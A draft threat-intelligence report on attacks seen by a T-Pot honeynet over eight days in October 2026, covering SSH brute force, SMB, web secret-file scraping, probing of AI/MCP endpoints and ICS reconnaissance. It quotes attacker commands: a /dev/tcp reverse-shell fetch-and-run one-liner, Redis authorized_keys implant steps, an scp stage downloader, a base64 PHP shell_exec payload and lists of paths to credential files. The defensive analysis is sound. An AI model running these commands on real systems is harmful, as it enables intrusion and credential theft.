---
title: "Eight days on a 30-service honeynet: what actually knocks, and what it does once inside"
date: 2026-10-10
summary: "A cross-protocol activity report from the honey-dip T-Pot honeynet, 2–10 October 2026. 4.44M events, 5,401 unique attacker IPs, 30+ exposed services — ranked by who shows up, what they try, and which sessions were genuinely interesting."
tags: ["honeypot", "t-pot", "threat-intel", "ssh", "smb", "ics", "mirai", "blue-team"]
classification: "TLP:AMBER — contains attacker IOCs. Decide per your own disclosure policy before publishing."
draft: true
---

> **Handling note.** Counts and analysis below exclude our own admin/VPN/test
> traffic (seven known addresses + the WireGuard mesh). Attacker IPs, credentials
> and raw commands are included for analysis; redact before any public post if your
> policy requires it. No attacker infrastructure was contacted to produce this.

## The setup, in one paragraph

**honey-dip** is a distributed [T-Pot](https://github.com/telekom-security/tpotce)
honeynet: three disposable cloud sensors shipping events over a WireGuard mesh to a
central Elasticsearch hive. **sensor01** ran a Siemens S7-300 ICS persona (plus a
broad honeypot set); **sensor02** was the general malware/Android sensor;
**sensor03** presented a Citrix ADC. Over **2–10 October 2026** the hive recorded
**4,439,545 events**. Stripping passive sensors (Suricata/P0f/Fatt) and our own
traffic leaves **657,626 honeypot interactions from 5,401 unique attacker IPs** —
the subject of this report.

One caveat shapes every number: **exposure windows differ.** sensor01's full
30-honeypot spread was internet-reachable only for ~11.5 hours on 2 October before
it was narrowed to the ICS/malware profile; SSH, SMB, HTTP(S), ADB and the ICS
ports then stayed open for the full 6.5–8 days across sensors. So a service that
was only open half a day and still drew hundreds of IPs is arguably *hotter* than
one open all week. The chart below flags which is which.

![Unique attacker IPs per exposed service](services-unique-ips.png)

---

## 1. The headline: SSH is a firehose, and one network is most of it

**SSH (port 22)** drew **1,519 unique IPs** and **303,095 events** — by far the most
*engaged* service (ADB-style "any TCP port" catchall aside). But the session volume
is wildly concentrated: of **60,988 Cowrie sessions**, **46,440 (76%) came from a
single operator** — **AS198364 (Banatsync Srl)**, just **77 IPs** spread across two
neighbouring `/24`s (`109.160.32.0/24`, `77.239.124.0/24`). This is one
industrial-scale SSH brute-force farm running flat-out for the whole window.

![SSH sessions per day, farm vs everyone else](ssh-sessions-by-day.png)

The farm is almost pure brute-force: **46,184 failed logins, a handful of successes,
and on success it runs exactly one command — `uname -s -v -n -r -m` — then leaves.**
It is harvesting valid credentials + box fingerprints for a later stage, not
deploying on contact.

### Credentials: the 2026 edition of the same old list

Across all SSH, **59,742 password login attempts** (59,201 failed / 541 "successful"
against Cowrie's permissive auth), plus 99 public-key logins. The top of the list is
depressingly familiar:

| Top usernames | Top passwords | Top username:password pairs |
|---|---|---|
| root (10,952) | 123456 (1,807) | root:password (855) |
| admin (2,220) | password (1,338) | admin:admin (122) |
| ubuntu (965) | 123 (645) | root:123456 (95) |
| user (632) | 1234 (532) | root:root (94) |
| deploy (442) | 12345678 (388) | root:admin (78) |
| test (330) | admin (331) | user:user (76) |
| debian (227) | P@ssw0rd (203) | root:1234 (71) |

Note the cloud-native drift: `deploy`, `ubuntu`, `azureuser`, `ethdocker`,
`postgres`, `git` all rank highly — these lists are tuned for cloud VMs and CI
boxes, not home routers. `Tronlong` (216) is an embedded/SBC vendor default.

### Client fingerprints tell you who's automated

By SSH client banner: **57,132 `SSH-2.0-Go`** sessions dominate (Go-based mass
scanners / brute tools), then PuTTY (two pinned versions, used by the hands-on-keyboard
actors), and a long tail of research scanners declaring themselves —
`ZGrab`, `Nmap-SSH2-Hostkey`, `Fingerprintx`, `makiko` (Paramiko fork). Two HASSH
values (`0a07365c…` and `16443846…`) cover **51,667 key exchanges**, almost all from
`SSH-2.0-Go` — a tight automation signature.

---

## 2. What the hands-on-keyboard SSH sessions actually did

Only **431 of 60,988 sessions typed any command at all** — the rest were pure
credential-stuffing. Those 431 are where the intent lives. The recurring playbooks:

**a) Recon-only fingerprinting (most common).** Variants of `uname -s -v -n -r -m`,
`/bin/uname …`, busybox probes, `cat /proc/cpuinfo`, `head -1 /proc/version`. Pure
"what did I land on?" triage, the farm's entire post-auth behaviour.

**b) The "MikroTik / crypto-wallet / Telegram" sweep** (5+ IPs, recurring):

```
/ip cloud print            # MikroTik RouterOS check
ifconfig; uname -a; cat /proc/cpuinfo
ps | grep '[Mm]iner'; ps -ef | grep '[Mm]iner'   # kill rival miners?
ls -la ~/.local/share/TelegramDesktop/tdata ... /dev/ttyGSM* /var/spool/sms/*
locate D877F783D5D3EF8Cs                           # Telegram desktop artifact hunt
```

This is a **credential/wallet/session-stealer triage**: it checks for MikroTik, for
existing miners, for Telegram Desktop session data (`tdata`) and for GSM/SMS gateway
hardware. One script, many source IPs — a shared toolkit.

**c) Reverse-shell one-liners via `/dev/tcp`.** A single actor
(`27.37.68.89`, CN) opened a burst of these over ~1 hour:

```
nohup bash -c "exec 6<>/dev/tcp/<peer>/60112 && echo -n 'GET /linux' >&6
               && cat 0<&6 > /tmp/<rand> && chmod +x /tmp/<rand> && /tmp/<rand> <tag>"
```

Across 72 sessions it pulled from **15 distinct peer IPs** on ports 60109–60145 —
but here's the twist: **it authenticated with an SSH public key, not a password.**

### The Redis → SSH-key → cross-protocol pivot (most interesting single actor)

`27.37.68.89` is the standout. It hit **both** the Redis honeypot (6379) and the SSH
honeypot, and the two are linked:

1. On **Redis**, it ran the classic unauthenticated-Redis RCE setup —
   `CONFIG SET dir /root/.ssh/`, `CONFIG SET dbfilename authorized_keys`,
   `SET x "<ssh-rsa key> root@localhost.localdomain"`, `save` — writing its public
   key into `authorized_keys`. It also tried the `MODULE LOAD /tmp/exp.so`
   module-loading RCE and a `SLAVEOF` replication-poisoning primitive pointed at its
   15 peer IPs.
2. On **SSH**, it then logged in **with that same key** (fingerprint
   `08:7f:9f:39:72:34:9e:c3:66:17:5b:f0:a8:7c:50:08`, 72 logins) and ran the
   `/dev/tcp` reverse-shell fetches.

That is a complete, self-consistent **Redis-unauth → key-implant → key-auth SSH →
second-stage pull** chain, captured end to end across two honeypots. The `/dev/tcp`
peers double as the `SLAVEOF` master list — the same 15 IPs — which suggests a
peer-to-peer or load-balanced fetch infrastructure rather than a single C2.

### Payload-delivery sessions (the ones that dropped files)

The sessions that uploaded/downloaded real malware map onto the families in the
companion malware report:

- **RedTail cryptominer** (`setup.sh`/`clean.sh` + 5 CPU builds `redtail.{x86_64,i686,arm7,arm8,riscv}`) — the single most-repeated upload set, from Dutch/German hosters (`130.12.180.51`, `77.90.185.20`), 11 times.
- **XorDDoS** (`skhqwensw`), **Prometei** (`sshd`/`upnpsetup`/`zsvc` + a Windows kit `sqhost.exe`/`rdpcIip.exe`/`7z.*`/`updates?.7z`), **Panchan** (`sshd`/`xinetd`), and a **Perl IRC DDoS bot** (`dred`) pulled from `192.227.210.190`.
- A recurring **SCP-over-sacrificial-key** downloader: sessions echo a throwaway
  OpenSSH private key + an SSH config to disk, then `scp -s … dlr@217.60.102.5:sh
  out_sh` to pull the next stage. The actor's own key comment is `dlr@sftp` — the
  same `dlr@` SFTP downloader seen tagging payloads `cve_2024_4577` on the web
  honeypots (see §4).

---

## 3. SMB (445) is pure volume; MSSQL is a password dictionary

**SMB (445)** was the biggest service by raw events — **313,268 Dionaea events from
542 IPs**. Four IPs account for most of it (one Indian Jio address alone produced
94,703 events), i.e. relentless EternalBlue-style scanning and exploit attempts. The
19 WannaCry variants in the malware set all arrived here. Suricata independently
logged **7,569 DoublePulsar backdoor-install attempts from 6 IPs** on 9–10 October —
WannaCry's propagation mechanism, still alive in 2026.

**MSSQL (1433)** drew only 24 IPs but **5,338 events** — almost all `sa` login
attempts cycling a password dictionary (`sa:P@ss123`, `sa:Passw0rd520`,
`sa:sa@2014`, hundreds of variants). Classic SQL-Server-on-the-internet brute force.
**MySQL (3306)**: `root`/`sa`/`admin` against 15 IPs. **FTP (21)**: 166 IPs, mostly
`anonymous` and scanner banners (`MGLNDD_…` = masscan's FTP probe).

---

## 4. Web: everyone is hunting secrets and a handful of CVEs

Three honeypots covered HTTP/HTTPS (Tanner on 80, h0neytr4p on 443/2087, Wordpot on
8080, CitrixHoneypot on sensor03's 443). The dominant behaviour across all of them
is **secret-file enumeration** — the modern replacement for vuln scanning:

```
/.env  /.env.local  /.env.production  /.env.backup  /.env.save  /config.json
/docker-compose.yml  /appsettings.json  /credentials.json  /secrets.yaml
/.git/config  /terraform.tfvars  /terraform.tfstate  /aws credentials...
```

h0neytr4p classified **543 hits as `env_config_file` and 225 as `git_config`**
harvesting. This is bots scraping for leaked cloud keys, DB creds and Terraform
state — if you leak a `.env`, it is found in minutes.

### The newest trend: AI/LLM endpoint probing

A small but notable slice went hunting for **AI-agent and LLM credentials** — a
category that barely existed a year ago:

```
/mcp   /mcp/   /api/mcp   /sse       # Model Context Protocol servers (23+17+11+11 hits)
/.claude/settings.json  /.claude/settings.local.json  /.claude.json
/.cursor/mcp.json  /.vscode/mcp.json  /.codeium/windsurf/mcp_config.json
/claude_desktop_config.json  /.config/Claude/claude_desktop_config.json
/v1/chat/completions  /v1/models  /openai_key.txt  /anthropic/config.json
/n8n/.env  /flowise/.env  /llm/credentials
```

The `/mcp`, `/sse` and `*/mcp.json` probes are scanners looking for **exposed Model
Context Protocol servers** — the connective tissue of AI agents — and for local
AI-tool config files that may hold API keys. Worth watching: this is reconnaissance
for an attack surface most orgs don't yet inventory.

### Actual exploit attempts (not just enumeration)

| CVE | What hit | Notes |
|---|---|---|
| **CVE-2024-4577** | PHP-CGI argument injection | the `dlr@` SCP-downloader actor delivered this via Tanner POST bodies — base64 `<?php shell_exec(base64_decode(...))` running the same `dlr@217.60.102.5` key-based fetch seen on SSH. 70 events, 12 IPs. |
| **CVE-2021-41773 / 42013** | Apache path traversal | handful of IPs, old but still swept |
| `androxgh0st` | the AndroxGh0st `.env`/Laravel scanner | its signature `0x[]=androxgh0st` POST appeared on Tanner **and** CitrixHoneypot |
| **MCP / `__proto__` probes** | `CveSweep…` multipart bodies with `"$1:__proto__:then"` prototype-pollution payloads | newer JS-framework RCE sweeps |

CitrixHoneypot (sensor03) also saw the Citrix-specific `/logon/LogonPoint/custom/…`
and `/vpn/pluginlist.xml` paths (CitrixBleed-style recon), plus an ONVIF camera
SOAP probe and GraphQL introspection (`IntrospectionQuery`).

---

## 5. RDP, VoIP, mail, printers — the quieter protocols

- **RDP (3389)** — 27 IPs, 5,326 events, but **only one IP actually attempted NLA
  auth** (251 times). It leaked **NetNTLM hashes** in the process (Cowrie-style
  capture): username `45d44ccdce9c`, WORKGROUP, full `hashcat`-format lines logged.
  The rest were bare connect/disconnect scans. One client banner was the telltale
  `Cookie: mstshash=hello` (masscan RDP probe).
- **SIP / VoIP (5060)** — 29 IPs, 1,035 events. Mostly `INVITE` floods toward
  premium-rate-looking numbers (`912408503606`, `12408503606`) — toll-fraud dialling
  — plus `REGISTER` brute force. User-agents include `friendly-scanner` (sipvicious),
  `VOIP`, and spoofed `Linksys-SPA942` / `Grandstream` / `Asterisk` strings.
- **SMTP (25/587)** — 16 IPs: `EHLO masscan`, `STARTTLS` probing, open-relay tests.
- **Printers** — IPP (631) drew Palo Alto Cortex Xpanse and zgrab research scans;
  Miniprint (9100) got PJL `@PJL` / UEL (`<ESC>%-12345X`) probes.
- **Honeytrap (catch-all TCP)** logged **2,069 IPs** across a huge port spread
  (4444, 7777, 9443, 34567, 1880, 50050, 5555…) in sensor01's 11.5-hour window
  alone — the clearest proof that *every* port is scanned constantly. Port 34567
  (Dahua DVR), 1880 (Node-RED), 50050 (Cobalt Strike default team-server port) and
  5555 all drew structured probes.

---

## 6. The ICS persona: who probes a fake Siemens S7-300

The most research-interesting surface. sensor01 presented a Siemens SIMATIC
S7-300 (Conpot) with S7comm (102), SNMP (161) and a spread of other ICS protocols.
Over the window, **110 IPs probed S7comm (102)** and **79 probed SNMP (161)**
(attacker-only — our own post-deploy S7/SNMP validation traffic is excluded).

### S7comm (TCP 102) — real protocol-level interrogation

Decoding the raw S7comm/COTP requests (static parse of the captured bytes) shows
these were **not** blind TCP scans — they spoke the protocol correctly:

| S7 operation | Requests | Unique IPs |
|---|---|---|
| COTP connection request (dst TSAP `0x010a`) | 49 | 48 |
| S7 "setup communication" | 37 | 37 |
| S7 userdata: **read SZL `0x001c`** (component ID — vendor/serial/plant name) | 35 | 35 |
| S7 userdata: **read SZL `0x0011`** (module ID — order number, firmware) | 40 | 37 |

SZL `0x0011` and `0x001c` are exactly the records a tool like `plcscan` or Nmap's
`s7-info.nse` reads to fingerprint a PLC's model, firmware and plant identifier.
**37 distinct IPs** ran a correct S7 handshake and asked our fake PLC "what are you?"
— genuine ICS reconnaissance, not noise. (One known residual tell: Conpot answers
SZL `0x0011` with a single short record, so Nmap's `s7-info` errors out — a scanner
fingerprint we did not fully close.)

### SNMP (161) — the persona held up

79 IPs issued SNMP gets. They asked for the sysDescr, sysName, sysObjectID and the
physical-entity table — and got back our grounded persona: *"Siemens, SIMATIC S7,
CPU 315-2 PN/DP, 6ES7 315-2EH13-0AB0, HW: 3, FW: V2.6"* / sysName `PLC-01`. The most
requested OIDs were `1.3.6.1.2.1.1.1.0` (sysDescr, 69×) and the printer/entity MIBs
scanners use to confirm a device model.

### Other ICS protocols probed

Guardian-AST tank gauges (10001) got the classic `I20100` in-tank-inventory query
(and our Conpot answered with a fake fuel-tank table); IEC 60870-5-104 (2404),
Kamstrup meters (1025), IPMI (623) and a Kamstrup management probe all drew a
handful of IPs. The takeaway: **ICS-aware scanning is routine and broad** — even a
cloud-hosted fake PLC gets correct protocol-level interrogation within hours.

---

## 7. Where it all comes from

By unique attacker IP, the top origin countries were **US (2,091), UK (493), France
(319), Germany (301), Netherlands (188), Belgium (171), Singapore (115)** — but this
is "where the VPS is," not "where the attacker is." The ASN view is more honest and
splits cleanly into three groups:

- **Research scanners (benign-ish):** ONYPHE (574), Censys (154), Driftnet (143),
  Hurricane Electric (132), and the big cloud ASNs they ride on (Google 747,
  Microsoft 284, DigitalOcean 185). Most declare themselves by PTR/user-agent and
  explain the "US/cloud" skew. (Shadowserver, which also scans ICS, did *not*
  appear in this window.)
- **Bulletproof/abuse hosting (the real adversaries):** AS198364 Banatsync (just
  77 IPs but 46,440 Cowrie sessions — the SSH farm), AS25369 Hydra Communications
  (400 IPs), plus the per-campaign hosters
  in the malware report (Newserverlife, DELUXHOST, TechTies, Storm Industries).
- **Compromised-device noise:** residential/telco ASNs (Jio, PLDT, Tata, Telkom)
  that dominate SMB/EternalBlue volume — these are infected boxes, not operators.

The single busiest **engaged** actors (across the most honeypot types) were Akamai
Connected Cloud (Linode) VPSs — e.g. `172.233.183.40` touched **10 different
honeypots** — classic rented-VPS multi-protocol scanning.

---

## 8. Takeaways for defenders

1. **Credential brute force is still the #1 commodity threat**, and it's
   concentrated: blocking a handful of abusive ASNs removes most of the volume.
   Key-only SSH defeats essentially all of it.
2. **Exposure is instant.** Every service drew structured, protocol-aware probes
   within hours — including a fake ICS PLC and brand-new MCP/AI endpoints. There is
   no "too obscure to be found."
3. **Secret-file scraping has replaced vuln scanning** as the default web attack.
   A leaked `.env`, `.git/config` or `terraform.tfstate` is found and used faster
   than you can rotate it.
4. **Watch the new surface:** `/mcp`, `/sse` and AI-tool config files are now being
   swept. If you run MCP servers or local AI tooling, inventory and firewall them
   now, before the exploitation catches up to the reconnaissance.
5. **Cross-protocol correlation pays off.** The single most complete attack we
   captured (Redis → SSH-key → reverse shell) was only legible because the hive
   indexed every honeypot together and let us pivot on one source IP.

---

## Appendix — numbers & method

- **Window:** 2026-10-02 08:57 UTC → 2026-10-10 07:14 UTC (partial first/last days).
- **Totals:** 4,439,545 hive events; after removing passive sensors (Suricata/P0f/
  Fatt/NGINX) and our own traffic, **657,626 honeypot interactions / 5,401 unique
  attacker IPs**.
- **Exposure windows:** sensor01 full honeypot spread ~11.5 h on 2 Oct, then ICS/
  malware profile; SSH/SMB/HTTP(S)/ADB/ICS open 6.5–8 days across sensors.
- **Excluded as self-traffic:** `162.225.16.124`, `149.88.17.132`, `149.88.17.138`,
  `104.248.147.202`, the three sensor public IPs, and `10.77.0.0/24`.
- **Data integrity caveats:** Suricata was blind to exploit payloads until
  2026-10-04 ~18:20 UTC (NIC GRO offload) and its CVE ruleset was inert until
  2026-10-08 (HOME_NET misconfig) — so §4's CVE counts undercount the early window.
- **Charts** regenerate from `reports/tools/charts-activity.py` against the
  aggregate file `samples/report-work/chartdata.json` (counts only, no IPs).
- **Reproduce** any figure from the offline dataset, e.g.:
  `zcat events/*.ndjson.gz | jq -c 'select(._source.type=="Cowrie")'`.
